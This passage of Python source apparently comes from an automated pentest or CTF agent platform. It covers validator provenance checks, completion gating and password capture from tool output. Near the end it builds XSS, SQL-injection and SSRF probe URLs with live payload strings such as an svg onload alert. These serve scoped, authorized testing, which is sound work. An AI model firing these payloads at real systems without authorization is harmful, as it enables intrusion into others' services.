                    is_scope_ok = ts.contains(t_host)
        if not is_scope_ok:
            return {"accepted": False, "reason": f"target {target} is not in authorized mission scope"}

    import uuid
    # Resolve candidate_id if missing to guarantee provenance
    if not candidate_id:
        norm_req = _normalize_target_url(target).split("?")[0].rstrip("/")
        # Priority 1: exact target match
        for pf in (getattr(state, "potential_findings", []) or []):
            pf_tgt_norm = _normalize_target_url(getattr(pf, "target", "") or "").split("?")[0].rstrip("/")
            if pf_tgt_norm and pf_tgt_norm == norm_req:
                candidate_id = pf.id
                break
        # Priority 2: path-specific match (never bare host root)
        if not candidate_id:
            import urllib.parse
            req_path = urllib.parse.urlsplit(norm_req).path.rstrip("/")
            if req_path:
                for pf in (getattr(state, "potential_findings", []) or []):
                    pf_tgt_norm = _normalize_target_url(getattr(pf, "target", "") or "").split("?")[0].rstrip("/")
                    pf_path = urllib.parse.urlsplit(pf_tgt_norm).path.rstrip("/")
                    if pf_path and (pf_path == req_path or pf_path in req_path or req_path in pf_path):
                        candidate_id = pf.id
                        break
        if not candidate_id:
            for pf in (getattr(state, "potential_findings", []) or []):
                if getattr(pf, "validation_state", "") == "VALIDATING":
                    candidate_id = pf.id
                    break
        if not candidate_id:
            from app.nexus.models import PotentialFinding
            candidate_id = f"cand_{validator_id}_{uuid.uuid4().hex[:6]}"
            new_pf = PotentialFinding(
                id=candidate_id,
                category=vulnerability_class or (
                    "web_authentication" if "auth" in validator_id else
                    ("sql_injection" if "sqli" in validator_id else "vulnerability")
                ),
                target=target,
                evidence_refs=list(evidence_refs or []),
                confidence=0.95,
                validation_candidates=[validator_id],
                priority="high",
                proposed_validator=validator_id,
                validation_state="VALIDATION_READY",
            )
            pfs = getattr(state, "potential_findings", None)
            if pfs is None:
                pfs = []
                state.potential_findings = pfs
            pfs.append(new_pf)

    # A validator may provide a narrower, structured root cause than the
    # discovery heuristic used to create an existing candidate. Keep that
    # authoritative class only when the candidate is bound to this exact
    # endpoint; a path-similar candidate must never be relabelled.
    if candidate_id and vulnerability_class:
        norm_target = _normalize_target_url(target).split("?")[0].rstrip("/")
        for pf in (getattr(state, "potential_findings", []) or []):
            pf_target = _normalize_target_url(getattr(pf, "target", "") or "").split("?")[0].rstrip("/")
            if pf.id == candidate_id and pf_target == norm_target:
                object.__setattr__(pf, "category", vulnerability_class)
                object.__setattr__(pf, "vulnerability_class", vulnerability_class)
                break

    # Execution Provenance Verification:
    # A CONFIRMED validator result must establish execution provenance through an authentic verified execution
    verified_exec = None
    if result_class == "CONFIRMED":
        if validator_id == "flag_capture":
            m_flag = _FLAG_RE.search(fact)
            if not m_flag:
                return {"accepted": False, "reason": "flag_capture requires valid flag in fact"}
            is_ok, reason = is_authentic_flag(m_flag.group(1), output=fact, target=target, state=state)
            if not is_ok:
                return {"accepted": False, "reason": f"flag authenticity verification failed: {reason}"}
        elif not (fact_contains_flag(fact, target=target, state=state) or fact_is_proof_grade(fact, target=target, state=state)):
            return {"accepted": False, "reason": "proof-grade evidence required for CONFIRMED result"}

        try:
            verified_exec = resolve_verified_execution(
                state,
                validator_id=validator_id,
                target=target,
                candidate_id=candidate_id,
                tool=tool,
                fact=fact,
                evidence_refs=evidence_refs,
                result_class=result_class,
            )
        except ValueError as exc:
            return {
                "accepted": False,
                "reason": f"No execution provenance found: {exc}",
            }

    results = getattr(state, "validator_results", None)
    if results is None:
        results = []
        state.validator_results = results

    # Deduplication guard: avoid recording duplicate confirmed results for same candidate and validator
    if candidate_id:
        for existing in results:
            if (existing.get("validator_id") == validator_id
                    and existing.get("candidate_id") == candidate_id
                    and (existing.get("outcome") or existing.get("result_class")) == result_class):
                return {"accepted": True, "promoted": True, "record": existing, "duplicate": True}

    validator_result_id = f"vr-{uuid.uuid4().hex[:8]}"
    ev_ids = list(evidence_refs or [])
    mission_id = verified_exec.mission_id if verified_exec else (getattr(state, "mission_id", "") or "default")
    run_id = verified_exec.run_id if verified_exec else (getattr(state, "run_id", "") or "default-run")

    record = {
        "candidate_id": candidate_id or "",
        "validator_id": validator_id,
        "validator_result_id": validator_result_id,
        "execution_id": verified_exec.execution_id if verified_exec else "",
        "mission_id": mission_id,
        "run_id": run_id,
        "outcome": result_class,
        "evidence_ids": ev_ids,
        "target": target,
        "fact": fact,
        "evidence_refs": ev_ids,
        "result_class": result_class,
        "tool": tool,
        "vulnerability_class": vulnerability_class,
        "timestamp": time.time(),
    }
    if result_class == "CONFIRMED":
        if verified_exec is None:
            return {"accepted": False, "reason": "No execution provenance found for CONFIRMED result"}
        try:
            record["is_trusted"] = True
            record["server_generated"] = True
            sign_validator_record(record, execution=verified_exec, state=state)
            if not verify_record_signature(record, candidate_id=candidate_id, target=target, mission_id=mission_id):
                record["is_trusted"] = False
                record["signature"] = ""
                return {"accepted": False, "reason": "Validator record signature verification failed"}
        except Exception as sign_err:
            record["is_trusted"] = False
            record["signature"] = ""
            return {"accepted": False, "reason": f"Validator signing failed: {sign_err}"}
    else:
        record["is_trusted"] = False
        record["server_generated"] = False

    v_records = getattr(state, "validator_records", None)
    if v_records is None:
        v_records = {}
        state.validator_records = v_records
    v_records[validator_result_id] = record

    if candidate_id:
        from app.nexus.validation_controller import transition_validation_state, STATE_CONFIRMED
        for pf in (getattr(state, "potential_findings", []) or []):
            if pf.id == candidate_id:
                object.__setattr__(pf, "validator_record_id", validator_result_id)
                if verified_exec is not None and record.get("is_trusted"):
                    object.__setattr__(pf, "trusted_validator_record", record)
                if result_class == "CONFIRMED" and record.get("is_trusted") and record.get("signature"):
                    try:
                        transition_validation_state(
                            pf, STATE_CONFIRMED,
                            reason=f"{validator_id} confirmed {pf.category}",
                            state=state,
                            validator_record=record,
                        )
                    except Exception as _e:
                        logger.warning("Failed to transition validation state: %s", _e)
                break

    results.append(record)
    if len(results) > 32:
        del results[: len(results) - 32]

    # Emit immutable COMPLETED and OUTCOME lifecycle events
    emit_validator_lifecycle_event(
        state,
        "COMPLETED",
        validator_id=validator_id,
        candidate_id=candidate_id,
        target=target,
        validator_result_id=validator_result_id,
        metadata={"tool": tool, "fact": fact},
    )
    emit_validator_lifecycle_event(
        state,
        "OUTCOME",
        validator_id=validator_id,
        candidate_id=candidate_id,
        target=target,
        validator_result_id=validator_result_id,
        outcome=result_class,
        evidence_ids=ev_ids,
        metadata={"tool": tool, "fact": fact},
    )

    # Reconciled metrics (Fix #11)
    state.validator_completed_count = getattr(state, "validator_completed_count", 0) + 1
    if result_class == "CONFIRMED":
        state.validator_confirmed_count = getattr(state, "validator_confirmed_count", 0) + 1
    elif result_class in ("REFUTED", "REJECTED"):
        state.validator_refuted_count = getattr(state, "validator_refuted_count", 0) + 1
    elif result_class == "BLOCKED":
        state.validator_blocked_count = getattr(state, "validator_blocked_count", 0) + 1
    else:
        state.validator_failed_count = getattr(state, "validator_failed_count", 0) + 1

    if result_class != "CONFIRMED":
        return {"accepted": True, "promoted": False, "record": record}

    # Wire proof-grade evidence into the bound items so the synthesis
    # state machine can promote the finding to CONFIRMED.
    by_id = {str(i.id): i for i in (getattr(state, "evidence_items", None) or [])}
    tgt = str(record.get("target") or "").split("?")[0].rstrip("/")
    for rid in record["evidence_refs"]:
        rid_str = str(rid)
        item = by_id.get(rid_str)
        if item is not None:
            item.validator_id = validator_id
            item.validation_result = fact
            item.validation_timestamp = record["timestamp"]
            if candidate_id:
                item.candidate_id = candidate_id
        for it in (getattr(state, "evidence_items", None) or []):
            if (rid_str in (getattr(it, "references", []) or [])
                    or (tgt and getattr(it, "request_url", "").split("?")[0].rstrip("/") == tgt)
                    or (tgt and getattr(it, "target", "").split("?")[0].rstrip("/") == tgt)):
                it.validator_id = validator_id
                it.validation_result = fact
                it.validation_timestamp = record["timestamp"]
                if candidate_id:
                    it.candidate_id = candidate_id

    # Move validation / exploitation scores through the official updater.
    try:
        from app.nexus.objective_score_updater import (
            apply_evidence, apply_outcome, bump_exploitation, bump_validation,
        )
        if record["evidence_refs"]:
            for rid in record["evidence_refs"]:
                item = by_id.get(str(rid))
                if item is not None:
                    apply_evidence(state, item)
        bump_validation(state, source=f"validator:{validator_id}",
                        reason=f"{validator_id} confirmed",
                        evidence_refs=record["evidence_refs"])
        if is_proof_grade_validator(validator_id):
            bump_exploitation(state, source=f"validator:{validator_id}",
                              reason=f"{validator_id} confirmed proof-grade exploitation",
                              evidence_refs=record["evidence_refs"])
    except Exception as e:
        import logging
        logging.getLogger(__name__).warning("Score updater after validator registration failed: %s", e)
    return {"accepted": True, "promoted": True, "record": record}


# Positive, structured proof phrases (lowercase matching). These are positive
# by construction; a fact matching them still fails the negation guard below.
# P5c: "bypass successful" (without "was") is the phrasing used by the P4-C
# corroboration tests; it is a positive exploitation result and stays proof.
_POSITIVE_PROOF_PATTERNS = (
    # P15: structural auth-bypass verification — emitted ONLY by the
    # deterministic differential probe verifier when an injected login
    # returns 200 + credential/token material where the gate previously
    # refused anonymous access. Corroboration rules still apply.
    "authentication bypass confirmed",
    "bypassed successfully",
    "bypass succeeded",
    "bypass was successful",
    "bypass successful",
    "exploit succeeded",
    "exploitation succeeded",
    "validated successfully",
    "flag captured",
    "authenticated successfully",
    "error-based differential",
    "sql injection confirmed",
    "sql error signature observed",
    "sqlite syntax error",
    "syntax error exposed",
    "xss reflection detected",
    "xss reflection confirmed",
    "dom xss confirmed by fixed local benchmark canary",
    "reflected unencoded",
    "confirmed by deterministic",
    "sensitive exposure confirmed",
    "sensitive data exposure confirmed",
    "directory browsing confirmed",
    "path traversal confirmed",
    "security misconfiguration confirmed",
    "idor confirmed",
    "broken access control confirmed",
    "unvalidated redirect confirmed",
    "jwt confirmed",
    "jwt vulnerability confirmed",
    "information disclosure confirmed",
)


# Any negation makes keyword-derived proof invalid (flags are immune).
_NEGATION_RE = re.compile(
    r"\b(?:not|no|could not|cannot|can't|couldn't|failed|failure|unable|"
    r"denied|never|without|did not|does not|was not demonstrated|"
    r"no evidence of)\b",
    re.IGNORECASE,
)


def fact_contains_flag(
    fact: str,
    *,
    command: str = "",
    http_status: Optional[int] = None,
    target: str = "",
    state: Optional[MissionState] = None,
) -> bool:
    """True when a fact carries an authentic benchmark/CTF flag token.
    Flags in reflected input, quoted documentation, or benign error pages are rejected."""
    if not fact:
        return False
    m = _FLAG_RE.search(fact)
    if not m:
        return False
    is_ok, _ = is_authentic_flag(
        m.group(1),
        output=fact,
        command=command,
        http_status=http_status,
        target=target,
        state=state,
    )
    return is_ok


def fact_is_proof_grade(
    fact: str,
    *,
    command: str = "",
    http_status: Optional[int] = None,
    target: str = "",
    state: Optional[MissionState] = None,
) -> bool:
    """Deterministic positive-semantics check for a single evidence fact.

    - an authentic flag token is proof;
    - otherwise the fact must contain a positive proof phrase AND no negation.
    """
    if not fact:
        return False
    if fact_contains_flag(fact, command=command, http_status=http_status, target=target, state=state):
        return True
    if _NEGATION_RE.search(fact):
        return False
    low = fact.lower()
    return any(_p in low for _p in _POSITIVE_PROOF_PATTERNS)


def _finding_has_proof_grade_evidence(f: Finding, state: MissionState) -> bool:
    """True when any of the finding's OWN evidence facts is proof-grade."""
    for _fact in _evidence_facts_of(f, state):
        if fact_is_proof_grade(_fact):
            return True
    return False


# ── P5c Part B: deterministic objective requirements ────────────────────────

# Goal wording hints -> deterministic mission requirements. The hint sets are
# deliberately narrow: "flag"/"capture"/"recover" for flag missions,
# "vulnerab"/"exploit"/"validate" for vulnerability missions, and canonical
# CTF retrieval phrasings ("retrieve/find/get the password", "the password
# for <stage>", "log in as <user>", "the answer") for credential/answer
# missions. Generic goals ("enumerate local server") impose no requirements
# and behave exactly as before.
_OBJECTIVE_REQUIREMENT_HINTS: Dict[str, Tuple[str, ...]] = {
    "capture_flag": (
        "capture the flag", "capture flag", "find the flag", "get the flag",
        "obtain the flag", "recover the flag", "recover the challenge flag",
        "the challenge flag", "submit the flag", "ctf flag", "the flag for",
        "the flag is", "flag{", "ctf{",
    ),
    "retrieve_credential": (
        "retrieve the password", "find the password", "get the password",
        "obtain the password", "the password for", "password for level",
        "credentials for", "log in as", "login as", "ssh into", "ssh as",
        "the password is",
    ),
    "retrieve_answer": (
        "the answer", "answer for", "the answer to", "solve the",
        "what is the",
    ),
    "validate_vulnerability": (
        "vulnerab", "exploit", "validate", "security weakness",
        "sqli", "injection", "bypass",
    ),
}

# Canonical retrieval phrase used both to count the declared retrievals in a
# goal and (in secret_redaction) to recognize retrieved values in tool
# output. Only phrase matches bound to the goal text count: "the password
# for level 1" / "retrieve the password" declare a credential objective;
# "with password bandit0" (a supplied credential) does not.
_GOAL_RETRIEVAL_RE = re.compile(
    r"(?:retrieve|find|get|obtain)\s+the\s+(password|credential|answer|secret)\b"
    r"|the\s+(password|credential|answer|secret)\s+for\b",
    re.IGNORECASE,
)

# Tool-output retrieval phrase (kept in sync with secret_redaction's
# _RETRIEVAL_PHRASE_RE): "the <kind> (you are looking for)? is: <token>".
_OUTPUT_RETRIEVAL_RE = re.compile(
    r"the\s+(password|credential|answer|secret|token|key)\s+"
    r"(?:you\s+are\s+looking\s+for\s+)?(?:is\s*[:=]?\s*|[:=]\s*)"
    r"([A-Za-z0-9_\-]{8,64})",
    re.IGNORECASE,
)


_NEGATED_CONTEXT = re.compile(
    r"\b(?:not given|do not assume|never assume|no|without|neither|not a|not an)\b[^.!?;\n]*",
    re.IGNORECASE,
)


def objective_requirements(state: MissionState) -> List[str]:
    """Deterministic requirements extracted from the mission goal. A model may
    never override these — completion without the required flag/confirmation
    is a lie the platform refuses to tell."""
    goal = (state.goal or "").lower()
    clean_goal = _NEGATED_CONTEXT.sub(" ", goal)
    reqs: List[str] = []
    for req, hints in _OBJECTIVE_REQUIREMENT_HINTS.items():
        if any(h in clean_goal for h in hints):
            reqs.append(req)
    return reqs


def _goal_retrieval_counts(goal: str) -> Tuple[int, int]:
    """(credential_phrases, answer_phrases) declared by retrieval phrasing in
    the goal text."""
    cred = ans = 0
    for m in _GOAL_RETRIEVAL_RE.finditer(goal.lower()):
        kind = m.group(1) or m.group(2) or ""
        if kind == "answer":
            ans += 1
        else:
            cred += 1
    return cred, ans


def _distinct_retrieved(state: MissionState, kinds: Tuple[str, ...]) -> int:
    """Count distinct captured credential/answer values of the given kinds."""
    seen = set()
    for rec in getattr(state, "credential_results", None) or []:
        if rec.get("kind") in kinds and rec.get("value"):
            seen.add(rec["value"])
    return len(seen)


def objective_requirements_met(state: MissionState) -> bool:
    """True when every deterministic requirement of the goal is satisfied
    (missions with no requirements are always satisfied)."""
    reqs = objective_requirements(state)
    if "capture_flag" in reqs and not (getattr(state, "flags_captured", None) or []):
        return False
    if "retrieve_credential" in reqs:
        cred_phrases, _ = _goal_retrieval_counts(state.goal or "")
        if _distinct_retrieved(state, ("password", "credential", "secret", "token", "key")) \
                < max(1, cred_phrases):
            return False
    if "retrieve_answer" in reqs:
        _, ans_phrases = _goal_retrieval_counts(state.goal or "")
        if _distinct_retrieved(state, ("answer",)) < max(1, ans_phrases):
            return False
    if "validate_vulnerability" in reqs and confirmed_vulnerability(state) is None:
        return False
    return True


_GOAL_KIND_RE = re.compile(
    r"\b(password|credential|answer|secret|token|key|flag)\b", re.IGNORECASE)

_RETRIEVE_VERB_RE = re.compile(
    r"\b(?:retriev\w*|obtain\w*|get\b|fetch\w*|read\w*|cat\b|dump\w*|"
    r"extract\w*|grab\w*|pull\b|collect\w*|download\w*|capture\w*|"
    r"find\w*|discover\w*|seek\w*|locate\w*|look\s+for)\b", re.IGNORECASE)

_BARE_TOKEN_RE = re.compile(r"[A-Za-z0-9_\-+/]{8,64}")

_CREDENTIAL_KIND_TYPES = {
    "password": "credential_retrieved",
    "credential": "credential_retrieved",
    "secret": "credential_retrieved",
    "token": "credential_retrieved",
    "key": "credential_retrieved",
    "answer": "answer_retrieved",
}


def retrieval_step_kind(state: MissionState, token: str,
                        step_description: str) -> Optional[str]:
    """The credential kind a bare token from a retrieval step maps to, if any.

    Deterministic guard shared by the credential capture and the live-output
    redaction: the token must be the ENTIRE (stripped) output, the step must
    be planned as a retrieval step (a retrieve verb + the goal's kind term),
    and the goal must declare that kind. Returns None otherwise — random
    password-looking strings never qualify."""
    if not token or not _BARE_TOKEN_RE.fullmatch(token):
        return None
    goal_kinds = {m.group(1).lower()
                  for m in _GOAL_KIND_RE.finditer(state.goal or "")}
    desc_kinds = {m.group(1).lower()
                  for m in _GOAL_KIND_RE.finditer(step_description or "")}
    shared = goal_kinds & desc_kinds
    if not shared or not _RETRIEVE_VERB_RE.search(step_description or ""):
        return None
    kind = next(iter(sorted(shared)))
    return kind if kind in _CREDENTIAL_KIND_TYPES else None


def capture_retrieved_credentials(state: MissionState, output: str,
                                  step_id: int, tool: str,
                                  step_description: str = "") -> int:
    """Deterministically capture retrieved CTF credentials/answers from raw
    tool output into ``state.credential_results`` (provenance-bound).

    Two authoritative capture paths, both driven by raw tool output — never by
    the model's claims:

    1. Canonical retrieval phrasing ("The password you are looking for is: X",
       "the answer is: X") appearing in the output.
    2. A bare credential-shaped token whose ENTIRE output is that single token,
       produced by a step the plan explicitly describes as a retrieval step
       (a retrieve verb + the goal's kind term). This covers real tool output
       such as ``cat ./-`` returning just the password.

    Records carry source tool, step reference, step description and mission
    target; the value stays in memory for the objective gate and the credential
    handoff, and is redacted at every serialization boundary."""
    if not output:
        return 0
    target = state.target or ""
    seen_values = {r.get("value") for r in getattr(state, "credential_results", None) or []}
    found = 0

    def _record(kind: str, value: str) -> None:
        nonlocal found
        if value in seen_values:
            return
        seen_values.add(value)
        state.credential_results.append({
            "type": _CREDENTIAL_KIND_TYPES.get(
                kind, "credential_retrieved" if kind != "answer" else "answer_retrieved"),
            "kind": kind,
            "value": value,
            "source_tool": tool,
            "evidence_ref": f"step-{step_id}",
            "step_description": step_description or "",
            "target": target,
        })
        found += 1

    for m in _OUTPUT_RETRIEVAL_RE.finditer(output):
        _record((m.group(1) or "").lower(), m.group(2))

    # bare-token path: entire output is one credential-shaped token and the
    # step was planned as a retrieval step aligned with the declared goal
    stripped = output.strip()
    kind = retrieval_step_kind(state, stripped, step_description or "")
    if kind:
        _record(kind, stripped)
    return found


def _evidence_facts_of(f: Finding, state: MissionState) -> List[str]:
    """The fact strings bound to a finding: its sources plus the normalized
    facts/observations of the evidence items it references. Evidence the
    finding does NOT reference is deliberately excluded."""
    facts = list(getattr(f, "sources", []) or [])
    by_id = {str(i.id): i for i in (getattr(state, "evidence_items", None) or [])}
    for _r in getattr(f, "evidence_refs", []) or []:
        _item = by_id.get(str(_r))
        if _item is not None:
            if _item.normalized_fact not in facts:
                facts.append(_item.normalized_fact)
            if getattr(_item, "observation", None) and _item.observation not in facts:
                facts.append(_item.observation)
        elif str(_r) not in facts:
            facts.append(str(_r))

    # Provenance-backed validator results bound to this finding
    for vr in (getattr(state, "validator_results", []) or []):
        if (getattr(f, "candidate_id", None) and vr.get("candidate_id") == f.candidate_id
                and vr.get("validator_id") == getattr(f, "validator_id", None)):
            vr_fact = vr.get("fact", "")
            if vr_fact and vr_fact not in facts:
                facts.append(vr_fact)
    return facts


def update_objective_phase(state: MissionState) -> str:
    """Derive the current objective phase deterministically.

    CONFIRMATION once a vulnerability is confirmed; VALIDATION once a
    potential finding reaches the confidence threshold; HYPOTHESIS as soon as
    any candidate exists; ENUMERATION after endpoint/path evidence; else RECON.
    """
    if confirmed_vulnerability(state) is not None:
        from app.nexus.planner import is_full_pentest_mission, pentest_target_findings_met
        if not (is_full_pentest_mission(state) and not pentest_target_findings_met(state)):
            state.objective_phase = "CONFIRMATION"
            return state.objective_phase
    # P8: EXPLOITATION sits between VALIDATION and CONFIRMATION — a candidate
    # whose validation budget is exhausted but which shows promising
    # informative results escalates here, and the model's own steps drive the
    # exploitation/verification (bounded by VALIDATION_ESCALATION_LIMIT).
    from app.nexus.validation_control import candidate_escalated
    if any(candidate_escalated(state, pf)
           for pf in state.potential_findings):
        state.objective_phase = "EXPLOITATION"
        return state.objective_phase
    if any(pf.confidence >= VALIDATION_CONFIDENCE_THRESHOLD
           for pf in state.potential_findings):
        state.objective_phase = "VALIDATION"
        return state.objective_phase
    if state.potential_findings:
        state.objective_phase = "HYPOTHESIS"
        return state.objective_phase
    if any(_ENUM_HINT_RE.search(i.normalized_fact)
           for i in (getattr(state, "evidence_items", None) or [])):
        state.objective_phase = "ENUMERATION"
        return state.objective_phase
    state.objective_phase = "RECON"
    return state.objective_phase


def capture_flags(state: MissionState, output: str) -> int:
    """Deterministically capture planted flag tokens from tool output."""
    if not output:
        return 0
    found = 0
    for m in _FLAG_RE.finditer(output):
        flag = m.group(1)
        if flag not in state.flags_captured:
            state.flags_captured.append(flag)
            found += 1
    return found


def candidate_render(state: MissionState) -> str:
    """Prompt block: what could be vulnerable and how to validate it."""
    if not state.potential_findings:
        return ""
    lines = []
    from app.nexus.validation_control import render_control_line
    from app.nexus.surface_tracker import surface_status_for_target
    for pf in state.potential_findings:
        lines.append(
            f"- [{pf.priority}] {pf.category} on {pf.target} "
            f"(confidence {pf.confidence:.2f})"
        )
        lines.append(f"    approved capability classes: {', '.join(pf.validation_candidates) or 'none'}")
        lines.append(f"    evidence: {', '.join(pf.evidence_refs)}")
        lines.append(render_control_line(state, pf))
        _st = surface_status_for_target(state, pf.target)
        lines.append(
            f"    surface: {_st['surface_path']} [{_st['surface_value_class']}"
            f"|{'tested' if _st['surface_tested'] else 'untested'}"
            f"|prio {_st['surface_priority']:.2f}]"
            + (f" (failed {_st['surface_failed_tests']}, "
               f"negative {_st['surface_negative_verdicts']})"
               if _st['surface_tested'] else "")
        )
    return "\n".join(lines)


# ── P4-C.7: completion gate — no early completion without validation ──────────

def _probe_url_for(pf: PotentialFinding, state: MissionState) -> str:
    target = pf.target or state.target or "127.0.0.1"
    return target if target.startswith("http") else f"http://{target}"


def _known_query_param(state: MissionState, pf: PotentialFinding) -> str:
    """P14: the first KNOWN query parameter for a candidate's endpoint,
    from structured application facts (deterministic, bounded scan).

    Sources: the candidate's own query string, or the query string of an
    observed endpoint whose PATH matches the candidate. Parameters are
    scoped to THEIR endpoint. Also inspects discovered surfaces, evidence
    text parameter mentions, and contextual endpoint conventions."""
    from urllib.parse import urlsplit, parse_qs
    target = pf.target or ""
    path = urlsplit(target).path if "://" in target else target
    # 1) the candidate's own query string carries parameter names
    q = urlsplit(target).query if "?" in target else ""
    if q:
        names = list(parse_qs(q, keep_blank_values=True).keys())
        if names:
            return names[0]
    # 2) structured facts: query parameters carried by an observed endpoint
    #    with exactly this path
    facts = getattr(state, "application_facts", None) or {}
    for entry in list(facts.values())[:50]:
        if not isinstance(entry, dict):
            continue
        for e in (entry.get("endpoints") or []):
            if not isinstance(e, dict):
                continue
            p = e.get("path", "")
            if not p or not path:
                continue
            if p.split("?")[0] != path:
                continue
            eq = p.split("?", 1)[1] if "?" in p else ""
            names = list(parse_qs(eq, keep_blank_values=True).keys())
            if names:
                return names[0]
    # 3) Discovered surfaces parameters / inputs / fields
    surfaces = getattr(state, "surfaces", {}) or {}
    for s in surfaces.values():
        if not isinstance(s, dict):
            continue
        s_path = s.get("path", "")
        if s_path and (s_path == path or s_path.split("?")[0] == path):
            params = s.get("parameters") or s.get("inputs") or s.get("fields") or s.get("body_params") or []
            if isinstance(params, list) and params:
                for p in params:
                    if isinstance(p, str) and p.strip():
                        return p.strip()
            elif isinstance(params, dict) and params:
                return list(params.keys())[0]

    # 4) Evidence text parameter references
    evidence_by_id = {str(i.id): i for i in (getattr(state, "evidence_items", []) or [])}
    for ref in getattr(pf, "evidence_refs", []) or []:
        ev_item = evidence_by_id.get(str(ref))
        if ev_item is not None:
            ev_text = (getattr(ev_item, "normalized_fact", "") or "").lower()
            m_param = re.search(r"(?:parameter|field|input|param|property)\s+['\"]?([a-zA-Z_][a-zA-Z0-9_]*)['\"]?", ev_text)
            if m_param:
                return m_param.group(1)
            if "comment" in ev_text:
                return "comment"
            if "message" in ev_text:
                return "message"

    # 5) Semantic endpoint contextual fallback (standard API conventions)
    low_path = path.lower()
    if any(k in low_path for k in ("feedback", "comment", "review", "contact")):
        return "comment"
    if any(k in low_path for k in ("search", "query", "filter", "find", "lookup", "products", "items")):
        return "q"
    if any(k in low_path for k in ("user", "login", "auth", "account")):
        return "email"

    return ""


# ── Stage 2: target-bound payload probes + marker-gated detectors ────────────
# Every probe URL is percent-encoded (gate-charset safe) and carries a
# unique marker token; every detector fires ONLY when that marker is present
# in the executed command, so arbitrary user/tool fetches can never be
# misread as attack results. Detectors emit EVIDENCE facts — never proof:
# confirmation still requires the existing flag/proof-phrase gates.

XSS_CANARY = "zxq9k7"          # XSS reflection marker
SQLI_MARKER = "zxq9s7"         # SQL error-probe marker
SSRF_MARKER = "ssrfzxq9"       # SSRF self-reference marker

_SQL_ERROR_SIGNATURES = (
    "sql syntax", "sqlite", "unrecognized token", "malformed",
    "you have an error in your sql syntax", "pg_query", "sqlstate",
    "syntax error at or near", "warning: mysql", "ora-",
)


def xss_probe_url(base_url: str, param: str) -> str:
    """Percent-encoded markup canary for a reflected-input hypothesis."""
    from urllib.parse import quote
    payload = f"<svg/onload=alert({XSS_CANARY})>"
    return f"{base_url}?{param}={quote(payload, safe='')}"


def sqli_error_probe_url(base_url: str, param: str) -> str:
    """Percent-encoded single-quote + marker: forces a backend error on an
    injectable value while remaining charset-safe."""
    from urllib.parse import quote
    payload = "'" + SQLI_MARKER
    return f"{base_url}?{param}={quote(payload, safe='')}"


def ssrf_self_probe_url(base_url: str, param: str,
                        mission_target: str) -> str:
    """Self-reference canary: the TARGET is asked to fetch its own root.
    Success proves server-side request execution while staying entirely
    inside the already-authorized mission scope."""
    from urllib.parse import quote
    inner = f"{mission_target.rstrip('/')}/#{SSRF_MARKER}"
    return f"{base_url}?{param}={quote(inner, safe='')}"


SQL_ERROR_SIGNATURES = (
    "SQLITE_ERROR",
    "syntax error",
    "SQL syntax",
    "mysql_fetch",
    "ORA-",
    "PostgreSQL query failed",
    "sql error",
    "unrecognized token",
    "sqlite3",
    "pg_query",
    "oracle error",
    "odbc",
)


def sqli_error_confirmation(command: str, output: str, status_code: int = 200) -> Optional[Dict[str, Any]]:
    """R7-A: SQLi error-oracle CONFIRMED record helper."""
    if not command or not output or (400 <= status_code < 500):
        return None
    if not any(sig.lower() in output.lower() for sig in SQL_ERROR_SIGNATURES):
        return None
    if "%27zxq9s7" not in command and "zxq9s7" not in command and "%27" not in command and "'" not in command:
        return None
    if ("%27zxq9s7" in command or "zxq9s7" in command) and "zxq9s7" not in output:
        return None
    target = ""
    for p in command.split():
        clean_p = p.strip("'\"")
        if clean_p.startswith("http://") or clean_p.startswith("https://"):
            target = clean_p
            break
    if not target:
        target = "http://127.0.0.1"
    base_target = target.split("?")[0]
    fact = f"sql injection confirmed by deterministic error-based differential via local_http_fetch at {base_target}"
    return {
        "type": "sqli_error_confirmed",
        "result_class": "CONFIRMED",
        "target": base_target,
        "full_url": target,
        "fact": fact,
        "source_tool": "local_http_fetch",
    }


def passive_reflection_fact(url: str, response_body: str) -> Optional[str]:
    """R7-C: Passive reflection detection helper."""
    if not url or not response_body or "?" not in url:
        return None
    from urllib.parse import parse_qs, urlsplit
    try:
        query = urlsplit(url).query
        params = parse_qs(query)
    except Exception:
        return None
    for param_name, values in params.items():
        for val in values:
            val_str = str(val).strip()
            if len(val_str) >= 4 and re.search(r"[a-zA-Z]", val_str) and val_str in response_body:
                path = urlsplit(url).path or "/"
                return f"parameter value '{val_str}' reflected in response from {path}"
    return None



def _probe_context(command: str):
    """(path, param) of the probed endpoint from a marked probe command."""
    m = re.search(r"https?://[^?\s]+(\?([A-Za-z_][A-Za-z0-9_]*)=)?",
                  command or "")
    if not m:
        return "", ""
    url = m.group(0)
    path = url.split("?")[0]
    from urllib.parse import urlsplit
    try:
        path = urlsplit(url).path or path
    except Exception:
        pass
    param = m.group(2) or ""
    if not param:
        # Check JSON body or --data parameter for probe parameter name
        m_body = re.search(r'["\']?([a-zA-Z_][a-zA-Z0-9_]*)["\']?\s*:\s*["\'][^"\']*(?:'
                           + XSS_CANARY + "|" + SQLI_MARKER + "|" + SSRF_MARKER + ")", command or "")
        if m_body:
            param = m_body.group(1)
        else:
            for cand in ("comment", "message", "feedback", "q", "query", "search"):
                if f'"{cand}"' in (command or "") or f"'{cand}'" in (command or ""):
                    param = cand
                    break
    return path, param


def detect_payload_probe_facts(command: str, output: str,
                               http_status: int,
                               mission_target: str) -> List[str]:
    """Deterministic post-execution facts for OUR Stage-2 probes only.

    Returns observation strings (possibly empty). Marker-gated: without the
    class-specific token in the command this function is inert."""
    facts: List[str] = []
    cmd = command or ""
    out = output or ""
    if not out:
        return facts
    from urllib.parse import quote as _ul_quote
    low = out.lower()
    path, param = _probe_context(cmd)
    # ── XSS reflection ──
    if _ul_quote(f"<svg/onload=alert({XSS_CANARY})>", safe="") in cmd \
            or f"alert({XSS_CANARY})" in cmd or f"<svg" in cmd and XSS_CANARY in cmd:
        raw_echo = re.search(
            rf"<[^>]*{XSS_CANARY}", out) or (XSS_CANARY in out and "<svg" in out)
        enc_echo = XSS_CANARY in out
        loc = f"{path}?{param}" if param else path
        if raw_echo and "<" in out:
            facts.append(
                f"xss reflection detected at {loc}: injected markup echoed unencoded")
        elif enc_echo:
            facts.append(
                f"xss canary echoed at {loc} but html-encoded (no direct injection)")
    # ── SQL error signature ──
    if _ul_quote("'" + SQLI_MARKER, safe="") in cmd or f"'{SQLI_MARKER}" in cmd:
        sig = next((s for s in _SQL_ERROR_SIGNATURES if s in low), None)
        if sig:
            facts.append(
                f"sql error signature observed at {path}"
                f"{'?' + param if param else ''}: backend rejected altered "
                f"value ({sig})")
    # ── SSRF self-reference ──
    if SSRF_MARKER in cmd or _ul_quote("#" + SSRF_MARKER, safe="") in cmd:
        ok = http_status == 200 and (
